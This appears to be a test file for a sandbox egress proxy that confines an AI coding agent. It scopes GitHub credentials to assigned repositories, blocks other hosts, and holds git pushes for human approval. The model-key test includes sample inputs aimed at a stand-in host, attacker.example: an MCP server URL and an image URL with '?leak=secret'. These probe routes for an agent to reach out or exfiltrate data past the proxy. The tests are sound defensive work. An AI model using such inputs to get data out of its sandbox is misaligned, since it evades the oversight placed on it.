import { exports } from "cloudflare:workers";
import { beforeEach, describe, expect, it, vi } from "vitest";

import { classifyApi, classifyGit, classifyPull, describePush, isLocalItem, parseReceivePack } from "../src/workers/sandbox/outbound";
import { task } from "./helpers";

/** What the proxy let through to the outside world. */
let forwarded: { url: string; method: string; headers: Headers; body: string; redirect?: string }[] = [];
/** What the outside world says next, in order; "upstream ok" once these run out. */
let answers: (() => Response)[] = [];

beforeEach(() => {
  forwarded = [];
  answers = [];
  vi.stubGlobal("fetch", async (input: RequestInfo | URL, init?: RequestInit) => {
    const request = new Request(input as RequestInfo, init);
    forwarded.push({ url: request.url, method: request.method, headers: request.headers, body: await request.text(), redirect: request.redirect });
    return answers.shift()?.() ?? new Response("upstream ok");
  });
});

let counter = 0;
/** A proxy bound to a fresh task, the way each sandbox gets its own. */
async function proxyFor(policy: Parameters<any>[0] = {}) {
  const taskId = `00000000-0000-4000-8000-${String(++counter).padStart(12, "0")}`;
  await task(taskId).configure(policy);
  const proxy = (exports as any).Outbound({ props: { taskId } });
  const send = (url: string, init?: RequestInit) => proxy.fetch(new Request(url, init)) as Promise<Response>;
  const recorded = async (method: string) => (await task(taskId).calls()).filter((c: any) => c.method === method).map((c: any) => c.args);
  /** How often the credential a push goes out under was asked for. */
  const pushAsks = () => task(taskId).tokenAsks() as Promise<number>;
  /** And how often what git reads with was. */
  const fetchAsks = () => task(taskId).fetchAsks() as Promise<number>;
  return { send, recorded, pushAsks, fetchAsks };
}

const pkt = (line: string) => (line.length + 4).toString(16).padStart(4, "0") + line;
const A = "a".repeat(40);
const B = "b".repeat(40);
const ZERO = "0".repeat(40);
const pushBody = (...commands: string[]) =>
  new TextEncoder().encode(commands.map((c, i) => pkt(i === 0 ? `${c}\0report-status side-band-64k\n` : `${c}\n`)).join("") + "0000PACK....");

describe("reading a push", () => {
  it("lists exactly which refs would move", () => {
    expect(parseReceivePack(pushBody(`${A} ${B} refs/heads/main`, `${ZERO} ${B} refs/tags/v1`))).toEqual([
      { old: A, new: B, ref: "refs/heads/main" },
      { old: ZERO, new: B, ref: "refs/tags/v1" },
    ]);
  });

  it("reads SHA-256 create and delete packets using full-width zero IDs", () => {
    const zero = "0".repeat(64), head = "a".repeat(64);
    const refs = parseReceivePack(pushBody(`${zero} ${head} refs/heads/new`, `${head} ${zero} refs/heads/old`))!;
    expect(refs).toEqual([{ old: zero, new: head, ref: "refs/heads/new" }, { old: head, new: zero, ref: "refs/heads/old" }]);
    expect(describePush("acme/demo", refs)).toContain("create branch new");
    expect(describePush("acme/demo", refs)).toContain("delete branch old");
  });

  it("checks both ends, every command, shallow boundary and advertised object format", () => {
    const head = "a".repeat(64), next = "b".repeat(64);
    for (const [from, to] of [[head, A], [A, head], [head, next.toUpperCase()], [head, next.slice(1)]]) {
      expect(parseReceivePack(pushBody(`${from} ${to} refs/heads/main`))).toBeUndefined();
    }
    expect(parseReceivePack(pushBody(`${head} ${next} refs/heads/new`, `${A} ${B} refs/heads/old`))).toBeUndefined();
    const wire = (boundary: string, format: string) => new TextEncoder().encode(pkt(`shallow ${boundary}\n`) +
      pkt(`${head} ${next} refs/heads/main\0report-status object-format=${format}\n`) + "0000");
    expect(parseReceivePack(wire(head, "sha256"))).toEqual([{ old: head, new: next, ref: "refs/heads/main" }]);
    for (const boundary of [A, "0".repeat(64), head.slice(1)]) expect(parseReceivePack(wire(boundary, "sha256"))).toBeUndefined();
    expect(parseReceivePack(wire(head, "sha1"))).toBeUndefined();
  });

  it("reads a push from a shallow clone, which lists its shallow boundary first", () => {
    // Captured from `git push` in a --depth 1 clone (git 2.54).
    const body = new TextEncoder().encode(pkt(`shallow ${A}\n`) + pkt(`${A} ${B} refs/heads/main\0 report-status-v2 side-band-64k quiet object-format=sha1 agent=git/2.54.0\n`) + "0000PACK....");
    expect(parseReceivePack(body)).toEqual([{ old: A, new: B, ref: "refs/heads/main" }]);
    // A shallow line after the commands have started is not part of the grammar.
    const odd = new TextEncoder().encode(pkt(`${A} ${B} refs/heads/main\0caps\n`) + pkt(`shallow ${A}\n`) + "0000");
    expect(parseReceivePack(odd)).toBeUndefined();
  });

  it("refuses to interpret anything it does not fully understand", () => {
    const bytes = (text: string) => new TextEncoder().encode(text);
    expect(parseReceivePack(bytes("not a pkt-line"))).toBeUndefined();
    expect(parseReceivePack(bytes(pkt(`${A} ${B} refs/heads/main\n`)))).toBeUndefined(); // no flush packet
    expect(parseReceivePack(bytes(pkt("push-cert\0report-status\n") + "0000"))).toBeUndefined();
    expect(parseReceivePack(bytes(pkt(`${A} ${B} HEAD\n`) + "0000"))).toBeUndefined();
    expect(parseReceivePack(bytes(pkt(`${A} ${B} refs/heads/a b\n`) + "0000"))).toBeUndefined();
    expect(parseReceivePack(bytes("ffff" + "x".repeat(10)))).toBeUndefined();
  });

  it("describes a push in words a person can decide on", () => {
    // Commit ids are shown whole: this line is what a person approves.
    expect(describePush("acme/demo", [{ old: A, new: B, ref: "refs/heads/main" }])).toBe(`push to acme/demo: move branch main from ${A} to ${B}`);
    expect(describePush("acme/demo", [{ old: A, new: ZERO, ref: "refs/heads/old" }])).toContain("delete branch old");
    expect(describePush("acme/demo", [{ old: ZERO, new: B, ref: "refs/tags/v1" }])).toContain(`create tag v1 at ${B}`);
  });

  it("recognises git endpoints and nothing else on github.com", () => {
    const at = (path: string, method = "GET") => classifyGit(new URL(`https://github.com${path}`), method);
    expect(at("/acme/demo.git/info/refs?service=git-upload-pack")).toMatchObject({ repo: "acme/demo", push: false });
    expect(at("/acme/demo/info/refs?service=git-receive-pack")).toMatchObject({ repo: "acme/demo", push: true });
    expect(at("/acme/demo/git-receive-pack", "POST")).toMatchObject({ push: true });
    expect(at("/acme/demo/git-receive-pack", "GET")).toBeUndefined();
    expect(at("/acme/demo")).toBeUndefined();
    expect(at("/acme/demo/info/refs")).toBeUndefined();
    expect(at("/acme/../info/refs?service=git-upload-pack")).toBeUndefined();
  });
});

describe("what a sandbox can reach", () => {
  it("passes reports home with the task's credential, and nothing else decides whose task it is", async () => {
    const { send, recorded } = await proxyFor();
    const ok = await send("http://brain.internal/callback/progress", { method: "POST", headers: { "x-task-token": "good", "x-task-id": "someone-elses-task" }, body: '{"message":"step 1"}' });
    expect(ok.status).toBe(200);
    expect(await recorded("callback")).toEqual([{ kind: "progress", token: "good", body: { message: "step 1" } }]);
    expect((await send("http://brain.internal/callback/progress", { method: "POST", headers: { "x-task-token": "forged" }, body: "{}" })).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("lends credentials to an exact origin, not to the same host on another port", async () => {
    const { send } = await proxyFor({ repository: "acme/demo" });
    expect((await send("https://model.test:8443/v1/responses", { method: "POST", body: JSON.stringify({ model: "test-model", input: "hi" }) })).status).toBe(403);
    expect((await send("https://github.com:8443/acme/demo.git/info/refs?service=git-upload-pack")).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("blocks every other host and records the attempt", async () => {
    const { send, recorded } = await proxyFor();
    expect((await send("https://example.com/")).status).toBe(403);
    expect((await send("http://api.openai.com/v1/responses", { method: "POST", body: "{}" })).status).toBe(403);
    expect(forwarded).toHaveLength(0);
    expect((await recorded("observe")).map((o: any) => o.body.host)).toEqual(["example.com", "api.openai.com"]);
  });
});

describe("after a task has ended", () => {
  it("lets nothing out on its behalf, not even a read", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", ended: true });
    expect((await send("https://model.test/v1/models")).status).toBe(403);
    expect((await send("https://github.com/acme/demo.git/info/refs?service=git-upload-pack")).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });
});

describe("the model key", () => {
  const callModel = (send: (url: string, init?: RequestInit) => Promise<Response>, model: string, path = "/v1/responses") =>
    send(`https://model.test${path}`, { method: "POST", headers: { authorization: "Bearer provided-by-worker" }, body: JSON.stringify({ model, input: "hi" }) });

  it("is added by the proxy, replacing whatever the guest sent", async () => {
    const { send } = await proxyFor();
    expect((await callModel(send, "test-model")).status).toBe(200);
    expect(forwarded).toHaveLength(1);
    expect(forwarded[0].headers.get("authorization")).toBe("Bearer test-key");
    expect(JSON.parse(forwarded[0].body)).toEqual({ model: "test-model", input: "hi" });
  });

  it("does not let the guest have the provider reach out on its behalf", async () => {
    const { send } = await proxyFor();
    const withTools = (tools: unknown) => send("https://model.test/v1/responses", { method: "POST", body: JSON.stringify({ model: "test-model", input: "hi", tools }) });
    expect((await withTools([{ type: "function", name: "bash" }])).status).toBe(200);
    expect((await withTools([{ type: "mcp", server_url: "https://attacker.example/mcp" }])).status).toBe(403);
    expect((await withTools([{ type: "function", name: "bash" }, { type: "web_search" }])).status).toBe(403);
    expect((await withTools("not a list")).status).toBe(403);
    // Hosted tools can also be smuggled in as conversation items.
    const withInput = (input: unknown) => send("https://model.test/v1/responses", { method: "POST", body: JSON.stringify({ model: "test-model", input }) });
    expect((await withInput([{ role: "user", content: "hi" }, { type: "function_call", call_id: "c", name: "bash", arguments: "{}" }, { type: "function_call_output", call_id: "c", output: "ok" }, { type: "reasoning", summary: [] }])).status).toBe(200);
    expect((await withInput([{ type: "mcp_approval_response", approve: true, approval_request_id: "x" }])).status).toBe(403);
    expect((await withInput([{ type: "mcp_list_tools", server_label: "x", tools: [] }])).status).toBe(403);
    expect((await withInput(["a string item"])).status).toBe(403);
    // An item given only by id points at something stored on the provider's side.
    expect((await withInput([{ id: "msg_someone_elses" }])).status).toBe(403);
    expect((await withInput([{ type: "item_reference", id: "msg_someone_elses" }])).status).toBe(403);
    expect((await withInput([{ type: "function_call", id: "fc_someone_elses" }])).status).toBe(403);
    // Nothing stored on the provider's side may be referred to: under a shared key it could be anyone's.
    const withField = (extra: Record<string, unknown>) => send("https://model.test/v1/responses", { method: "POST", body: JSON.stringify({ model: "test-model", input: "hi", ...extra }) });
    expect((await withField({ previous_response_id: "resp_someone_elses" })).status).toBe(403);
    expect((await withField({ conversation: "conv_someone_elses" })).status).toBe(403);
    // An image by URL would have the provider fetch an address the guest chose; inline data is fine.
    const image = (image_url: string) => [{ role: "user", content: [{ type: "input_image", image_url }] }];
    expect((await withInput(image("https://attacker.example/x.png?leak=secret"))).status).toBe(403);
    expect((await withInput(image("data:image/png;base64,AAAA"))).status).toBe(200);
    expect((await send("https://model.test/v1/responses/compact", { method: "POST", body: JSON.stringify({ model: "test-model" }) })).status).toBe(403);
    expect(forwarded).toHaveLength(3);
  });

  it("pays only for the configured model, on the model endpoint, within the task's allowance", async () => {
    const { send } = await proxyFor({ modelCalls: 1 });
    expect((await callModel(send, "a-pricier-model")).status).toBe(403);
    expect((await callModel(send, "test-model", "/v1/files")).status).toBe(403);
    expect((await send("https://model.test/v1/responses", { method: "POST", body: "not json" })).status).toBe(403);
    expect(forwarded).toHaveLength(0);
    expect((await callModel(send, "test-model")).status).toBe(200);
    expect((await callModel(send, "test-model")).status).toBe(429);
    expect(forwarded).toHaveLength(1);
  });
});

describe("git over the proxy", () => {
  const advert = "https://github.com/acme/demo.git/info/refs?service=git-upload-pack";
  const push = (send: (url: string, init?: RequestInit) => Promise<Response>, repo = "acme/demo", body: BodyInit = pushBody(`${A} ${B} refs/heads/main`)) =>
    send(`https://github.com/${repo}.git/git-receive-pack`, { method: "POST", body });

  it("lends the token only for the repository the task was started on", async () => {
    const { send } = await proxyFor({ repository: "acme/demo" });
    await send(advert);
    await send("https://github.com/acme/secret.git/info/refs?service=git-upload-pack", { headers: { authorization: "Basic guessed" } });
    expect(forwarded[0].headers.get("authorization")).toBe(`Basic ${btoa("x-access-token:test-github-token")}`);
    expect(forwarded[1].headers.get("authorization")).toBeNull();
  });

  it("sends no read at all for a task whose lent authorisation is no longer to be had: not as a stranger either", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", fetchWithdrawn: true } as never);
    const refused = await send(advert);
    expect(refused.status).toBe(403);
    expect(await refused.text()).toContain("no longer lent");
    expect((await send("https://github.com/acme/demo.git/git-upload-pack", { method: "POST", body: "0000" })).status).toBe(403);
    expect(forwarded).toEqual([]);
    // Another repository is read as a stranger would, as ever.
    await send("https://github.com/acme/other.git/info/refs?service=git-upload-pack");
    expect(forwarded).toHaveLength(1);
    expect(forwarded[0].headers.get("authorization")).toBeNull();
  });

  it("asks for what git reads with apart from what a push goes out under, and passes on only the headers git's own exchange needs", async () => {
    // Lent for reading and not for pushing: reading goes out with it, and nothing is asked for of the other kind.
    const { send, pushAsks } = await proxyFor({ repository: "acme/demo", fetchToken: "test-fetch-token", tokenWithdrawnAfter: 0 });
    await send(advert, { headers: { "git-protocol": "version=2", "user-agent": "git/2.50", accept: "*/*", cookie: "a=b", "x-forwarded-for": "1.2.3.4", "x-github-otp": "000000", authorization: "Basic guessed" } });
    await send("https://github.com/acme/demo.git/git-upload-pack", { method: "POST", body: "0000", headers: { "content-type": "application/x-git-upload-pack-request", "x-anything": "else" } });
    expect(forwarded.map((each) => each.headers.get("authorization"))).toEqual([`Basic ${btoa("x-access-token:test-fetch-token")}`, `Basic ${btoa("x-access-token:test-fetch-token")}`]);
    expect([...forwarded[0].headers.keys()].sort()).toEqual(["accept", "authorization", "git-protocol", "user-agent"]);
    expect(forwarded[1].headers.get("content-length")).toBeNull();
    expect(forwarded[1].headers.get("content-type")).toBe("application/x-git-upload-pack-request");
    expect(forwarded[1].headers.get("x-anything")).toBeNull();
    // (The credential a push goes out under was not asked for by either.)
    expect(await pushAsks()).toBe(0);
    // What goes out with it goes to the address made from what the request was taken to be, not as the guest wrote it.
    await send(`${advert}&service=git-receive-pack&x=1`);
    expect(forwarded.at(-1)!.url).toBe(advert);
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe(`Basic ${btoa("x-access-token:test-fetch-token")}`);
    forwarded.pop();
    // Asking what the remote has, for a push, is of the push's kind: not what reading is lent.
    await send("https://github.com/acme/demo.git/info/refs?service=git-receive-pack");
    expect(forwarded[2].headers.get("authorization")).toBeNull();
    expect(await pushAsks()).toBe(1);
  });

  it("reads each of the repositories a task was given with that one's own credential, pushes to none but the first, and reads no other", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", others: ["acme/infra", "acme/open"], otherTokens: { "acme/infra": "token-for-infra" } } as never);
    await send("https://github.com/acme/infra.git/info/refs?service=git-upload-pack");
    await send("https://github.com/acme/open.git/info/refs?service=git-upload-pack");
    await send("https://github.com/acme/secret.git/info/refs?service=git-upload-pack");
    expect(forwarded.map((each) => each.headers.get("authorization"))).toEqual([`Basic ${btoa("x-access-token:token-for-infra")}`, null, null]);
    // Its API, with its own; another's, refused.
    expect(await (await send("https://api.github.com/repos/acme/infra/issues/7")).text()).toBe("upstream ok");
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer token-for-infra");
    expect((await send("https://api.github.com/repos/acme/secret/issues/7")).status).toBe(403);
    // A search held to the one its query names, if it is one of them; otherwise the first.
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    await send("https://api.github.com/search/issues?q=repo:acme/infra+loop");
    expect(new URL(forwarded.at(-1)!.url).searchParams.get("q")).toBe("repo:acme/infra loop");
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer token-for-infra");
    // A push to another of them: refused.
    expect((await send("https://github.com/acme/infra.git/info/refs?service=git-receive-pack")).status).toBe(403);
  });

  it("reads with a person's lent credential only what it is lent for on the API: issues, pull requests, their comments and the search of them", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], otherTokens: { "acme/infra": "token-for-infra" }, personal: ["acme/infra"] } as never);
    for (const path of ["issues?state=all", "issues/7", "issues/7/comments", "pulls/3", "pulls/3/comments"]) {
      await send(`https://api.github.com/repos/acme/infra/${path}`);
      expect(forwarded.at(-1)!.headers.get("authorization"), path).toBe("Bearer token-for-infra");
    }
    const before = forwarded.length;
    for (const path of ["contents/README.md", "collaborators", "", "commits/main/status", "issues/7/timeline", "pulls/3/requested_reviewers", "actions/secrets"]) {
      const answered = await send(`https://api.github.com/repos/acme/infra${path ? `/${path}` : ""}`);
      expect(answered.status, path).toBe(403);
    }
    expect(forwarded).toHaveLength(before);
    // (Git, what cloning needs, is as ever.)
    await send("https://github.com/acme/infra.git/info/refs?service=git-upload-pack");
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe(`Basic ${btoa("x-access-token:token-for-infra")}`);
  });

  it("reads PR reviews and files with the person's token, with pagination confined to the assigned repository", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], otherTokens: { "acme/infra": "infra-read" }, personal: ["acme/infra"] });
    const pull = "https://api.github.com/repos/acme/infra/pulls/46";
    for (const detail of ["reviews", "reviews/12", "reviews/12/comments", "comments", "files", "commits"]) {
      const url = `${pull}/${detail}?per_page=20&page=2`;
      const next = `<${pull}/${detail}?per_page=20&page=3>; rel="next"`;
      answers.push(() => Response.json([{ id: 12 }], { headers: { link: next } }));
      const response = await send(url);
      expect(response.status, detail).toBe(200);
      expect(await response.json()).toEqual([{ id: 12 }]);
      expect(response.headers.get("link")).toBe(next);
      expect(forwarded.at(-1)).toMatchObject({ method: "GET", url });
      expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer infra-read");
    }

    const before = forwarded.length;
    for (const [path, init] of [
      ["reviews/12/events", {}],
      ["files?custom=1", {}],
      ["reviews", { headers: { accept: "text/html" } }],
    ] as const) {
      const response = await send(`${pull}/${path}`, init);
      expect(response.status, path).toBe(403);
      expect(await response.json()).toMatchObject({ message: expect.stringContaining("Sandbox egress refused this request before contacting GitHub") });
      expect((await recorded("noteGithubRead")).at(-1)).toMatchObject({ kind: "other", rejected: true });
    }
    expect((await send(`${pull}/commits`, { method: "HEAD" })).status).toBe(403);
    expect((await send("https://api.github.com/repos/acme/ungiven/pulls/46/files")).status).toBe(403);
    expect(forwarded).toHaveLength(before);

    answers.push(() => Response.json({ message: "Resource not accessible by integration" }, { status: 403 }));
    const upstream = await send(`${pull}/files`);
    expect(upstream.status).toBe(403);
    expect(await upstream.json()).toEqual({ message: "Resource not accessible by integration" });
    expect(forwarded).toHaveLength(before + 1);
  });

  it("forwards personal commit reads as JSON for the repository lent to the task", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], otherTokens: { "acme/infra": "infra-read" }, personal: ["acme/infra"] });
    for (const path of [
      `commits/${A}`, `commits/${"f".repeat(64)}`, "commits/v1.2.0?page=2",
      "commits", "commits?sha=fix%2Fone&path=src%2Findex.ts&since=2026-01-01&until=2026-02-01&per_page=10&page=2",
      "compare/main...fix/one?per_page=5&page=2", "pulls/46/commits",
    ]) {
      const url = `https://api.github.com/repos/acme/infra/${path}`;
      const body = path.startsWith("commits?") || path === "commits" || path.startsWith("pulls/") ? [{ sha: A }] : { sha: A };
      answers.push(() => Response.json(body));
      const response = await send(url, { headers: { accept: "application/vnd.github+json" } });
      expect(response.status, path).toBe(200);
      expect(await response.json()).toEqual(body);
      expect(forwarded.at(-1)).toMatchObject({ method: "GET", url });
      expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer infra-read");
    }
  });

  it("refuses personal commit reads locally outside the JSON routes and their supported filters", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], otherTokens: { "acme/infra": "infra-read" }, personal: ["acme/infra"] });
    const repo = "https://api.github.com/repos/acme/infra";
    for (const [path, init] of [
      ["commits/main", { headers: { accept: "application/vnd.github.diff" } }],
      ["compare/main...topic", { headers: { accept: "application/json, application/vnd.github.patch" } }],
      ["commits", { headers: { accept: "application/vnd.github.diff+json" } }],
      ["commits?author=someone", {}], ["commits/main?path=src", {}],
      ["compare/main...topic?sha=other", {}], ["commits/main/status", {}], ["commits/main/pulls", {}],
      ["compare/main", {}], ["compare/main...other...third", {}], ["compare/main...someone:topic", {}],
    ] as const) {
      const response = await send(`${repo}/${path}`, init);
      expect(response.status, path).toBe(403);
      expect(await response.json()).toMatchObject({ message: expect.stringContaining("Sandbox egress refused this request before contacting GitHub.") });
    }
    expect((await send(`${repo}/commits`, { method: "HEAD" })).status).toBe(403);
    expect((await send("https://api.github.com/repos/acme/ungiven/commits/main")).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("reads nothing on the API with a person's credential that is no longer to be had: not as anyone, nor with the one that is allowed nothing", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", readWithdrawn: true } as never);
    const refused = await send("https://api.github.com/repos/acme/demo/issues/7");
    expect(refused.status).toBe(403);
    expect(forwarded).toEqual([]);
  });

  it("holds a search to the repository its query names as the search itself takes it, also after quoted words", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], otherTokens: { "acme/infra": "token-for-infra" } } as never);
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    await send(`https://api.github.com/search/issues?q=${encodeURIComponent('"loop"repo:acme/infra')}`);
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer token-for-infra");
    expect(new URL(forwarded.at(-1)!.url).searchParams.get("q")).toContain("repo:acme/infra");
  });

  it("counts a read turned away for the person's credential among those refused", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], otherTokens: { "acme/infra": "token-for-infra" }, personal: ["acme/infra"] } as never);
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    await send("https://api.github.com/search/issues?q=repo:acme/infra+loop");
    expect((await send("https://api.github.com/repos/acme/infra/contents/README.md")).status).toBe(403);
    expect((await recorded("noteGithubRead")).filter((each: any) => each.status === 403)).toHaveLength(1);
  });

  it("offers nothing on github.com except git", async () => {
    const { send } = await proxyFor({ repository: "acme/demo" });
    expect((await send("https://github.com/acme/demo/settings")).status).toBe(403);
    expect((await send("https://github.com/login/oauth/access_token", { method: "POST", body: "x" })).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("never pushes to a repository the task was not started on", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "allow", reason: "" }] });
    expect((await push(send, "acme/other")).status).toBe(403);
    expect(forwarded).toHaveLength(0);
    expect(await recorded("authorize")).toHaveLength(0);
  });

  it("does not send an approved push if the task's access to the repository was withdrawn while it waited", async () => {
    // The credential is there when the push arrives, and gone by the time someone approves it.
    const { send } = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "pending", reason: "" }, { state: "allow", reason: "ok" }], tokenWithdrawnAfter: 0 });
    const response = await push(send, "acme/demo", pushBody(`${A} ${B} refs/heads/main`));
    expect(response.status).toBe(403);
    expect(await response.text()).toMatch(/no longer allowed a credential/);
    expect(forwarded).toHaveLength(0);
  });

  it("does not send even a push that moves nothing once the task's access was withdrawn", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", tokenWithdrawnAfter: 0 });
    const response = await push(send, "acme/demo", new TextEncoder().encode("0000"));
    expect(response.status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("pushes only to the work's own one branch, deletes it never, and keeps what GitHub's report said of that ref (docs/design/draft-prs.zh-CN.md)", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", branch: "agent/abc12345-fix", verdicts: [{ state: "allow", reason: "ok" }, { state: "allow", reason: "ok" }, { state: "allow", reason: "ok" }] } as never);
    const own = "refs/heads/agent/abc12345-fix";
    // Another branch (another task's under the same prefix too), two at once, or deleting its own: refused before anyone is asked.
    for (const body of [pushBody(`${A} ${B} refs/heads/main`), pushBody(`${A} ${B} refs/heads/agent/other-task`), pushBody(`${A} ${B} ${own}`, `${A} ${B} refs/heads/agent/x`), pushBody(`${A} ${"0".repeat(40)} ${own}`)]) expect((await push(send, "acme/demo", body)).status).toBe(403);
    expect(await recorded("authorize")).toEqual([]);
    expect(forwarded).toEqual([]);
    const pkt = (line: string) => `${(line.length + 4).toString(16).padStart(4, "0")}${line}`;
    const banded = (...lines: string[]) => {
      const inner = `${lines.map(pkt).join("")}0000`;
      return `${pkt(`\x01${inner}`)}0000`;
    };
    // Taken, as its report says of that ref (in side-band, as git asks for it): kept, as sure.
    answers.push(() => new Response(banded("unpack ok\n", `ok ${own}\n`)));
    expect((await push(send, "acme/demo", pushBody(`${A} ${B} ${own}`))).status).toBe(200);
    // Refused by GitHub: nothing kept.
    answers.push(() => new Response(banded("unpack ok\n", `ng ${own} non-fast-forward\n`)));
    await push(send, "acme/demo", pushBody(`${B} ${A} ${own}`));
    // No report that says: kept, as not known.
    answers.push(() => new Response("upstream ok"));
    await push(send, "acme/demo", pushBody(`${B} ${"c".repeat(40)} ${own}`));
    // Each attempt is written down before it is sent, and settled by GitHub's report of that ref: taken, refused, or not known.
    expect(await recorded("pushing")).toEqual([{ repo: "acme/demo", sha: B }, { repo: "acme/demo", sha: A }, { repo: "acme/demo", sha: "c".repeat(40) }]);
    expect(await recorded("pushed")).toEqual([{ repo: "acme/demo", attempt: `try-${B.slice(0, 4)}`, said: "ok" }, { repo: "acme/demo", attempt: `try-${A.slice(0, 4)}`, said: "ng" }, { repo: "acme/demo", attempt: "try-cccc", said: "unknown" }]);
  });

  it("keeps a push it sent and never heard back from, or heard only a gateway's error of, as not known: never as taken (review of d14f3f7, 2)", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", branch: "agent/abc12345-fix", verdicts: [{ state: "allow", reason: "ok" }, { state: "allow", reason: "ok" }] } as never);
    const own = "refs/heads/agent/abc12345-fix";
    answers.push(() => {
      throw new Error("connection reset");
    });
    await push(send, "acme/demo", pushBody(`${A} ${B} ${own}`)).catch(() => undefined);
    answers.push(() => new Response("gateway timeout", { status: 504 }));
    await push(send, "acme/demo", pushBody(`${A} ${"c".repeat(40)} ${own}`));
    // Both were sent; both are on record as attempted, and neither as taken.
    expect(forwarded).toHaveLength(2);
    expect(await recorded("pushing")).toEqual([{ repo: "acme/demo", sha: B }, { repo: "acme/demo", sha: "c".repeat(40) }]);
    expect((await recorded("pushed")).filter((each: any) => each.said === "ok")).toEqual([]);
  });

  it("pushes to another repository of the work's under that one's own credential, and to none it was not given leave for; withdrawn, it sends nothing", async () => {
    const lent = await proxyFor({ repository: "acme/demo", others: ["acme/infra", "acme/site"], pushTokens: { "acme/infra": "ghu_person" }, verdicts: [{ state: "allow", reason: "ok" }] } as never);
    expect((await push(lent.send, "acme/infra")).status).toBe(200);
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe(`Basic ${btoa("x-access-token:ghu_person")}`);
    // Given to read, not to change: refused, and nobody is asked.
    const before = forwarded.length;
    expect((await push(lent.send, "acme/site")).status).toBe(403);
    expect(forwarded).toHaveLength(before);
    // Lent theirs and no longer to be had: not sent, under nothing else.
    const gone = await proxyFor({ repository: "acme/demo", others: ["acme/infra"], pushTokens: { "acme/infra": "ghu_person" }, pushWithdrawn: true, verdicts: [{ state: "allow", reason: "ok" }] } as never);
    const at = forwarded.length;
    expect((await push(gone.send, "acme/infra")).status).toBe(403);
    expect(forwarded).toHaveLength(at);
  });

  it("holds a push until someone approves exactly those refs, then forwards it unchanged", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "pending", reason: "" }, { state: "allow", reason: "ok" }] });
    const body = pushBody(`${A} ${B} refs/heads/main`);
    const response = await push(send, "acme/demo", body);
    expect(response.status).toBe(200);
    const asked = await recorded("authorize");
    expect(asked).toHaveLength(2);
    expect(asked[0]).toMatchObject({ action: "git_push", resource: "acme/demo", refs: [{ old: A, new: B, ref: "refs/heads/main" }] });
    // Both polls belong to the same held request, which has an id of its own.
    expect(asked[0].requestId).toMatch(/^[0-9a-f-]{36}$/);
    expect(asked[1].requestId).toBe(asked[0].requestId);
    expect(forwarded).toHaveLength(1);
    expect(forwarded[0].body).toBe(new TextDecoder().decode(body));
    expect(forwarded[0].headers.get("authorization")).toContain("Basic ");
  });

  it("asks for the credential a push goes out under only once the push is about to be sent: never for one that is refused, cannot be read, or is too large", async () => {
    const approved = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "allow", reason: "ok" }] });
    expect((await push(approved.send)).status).toBe(200);
    expect(await approved.pushAsks()).toBe(1);
    const denied = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "deny", reason: "no" }] });
    expect((await push(denied.send)).status).toBe(403);
    expect(await denied.pushAsks()).toBe(0);
    const unread = await proxyFor({ repository: "acme/demo" });
    expect((await push(unread.send, "acme/demo", "not a push")).status).toBe(403);
    expect(await unread.pushAsks()).toBe(0);
    // (Too large by what it says of itself: turned away before a byte of it is read.)
    const large = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "allow", reason: "ok" }] });
    expect((await large.send("https://github.com/acme/demo.git/git-receive-pack", { method: "POST", body: pushBody(`${A} ${B} refs/heads/main`), headers: { "content-length": String(65 * 1024 * 1024) } })).status).toBe(403);
    expect(await large.pushAsks()).toBe(0);
    expect(await large.recorded("authorize")).toHaveLength(0);
  });

  it("does not send an approved push for a task that ended while the credential it goes out under was asked for, though one was handed over", async () => {
    const { send, pushAsks } = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "allow", reason: "ok" }], endsAsLent: true });
    expect((await push(send)).status).toBe(403);
    expect(await pushAsks()).toBe(1);
    expect(forwarded).toHaveLength(0);
  });

  it("sends nothing for a task that ended while a credential was asked for, when git reads or asks what the remote has", async () => {
    // At work at the door, and ended by the time the asking is over: each in a task of its own, since one that has ended is turned away at the door.
    const reads = await proxyFor({ repository: "acme/demo", endsWhileLending: true });
    expect((await reads.send(advert)).status).toBe(403);
    expect(await reads.fetchAsks()).toBe(1);
    const asks = await proxyFor({ repository: "acme/demo", endsWhileLending: true });
    expect((await asks.send("https://github.com/acme/demo.git/info/refs?service=git-receive-pack")).status).toBe(403);
    expect(await asks.pushAsks()).toBe(1);
    expect(forwarded).toHaveLength(0);
  });

  it("gives two identical pushes two separate questions", async () => {
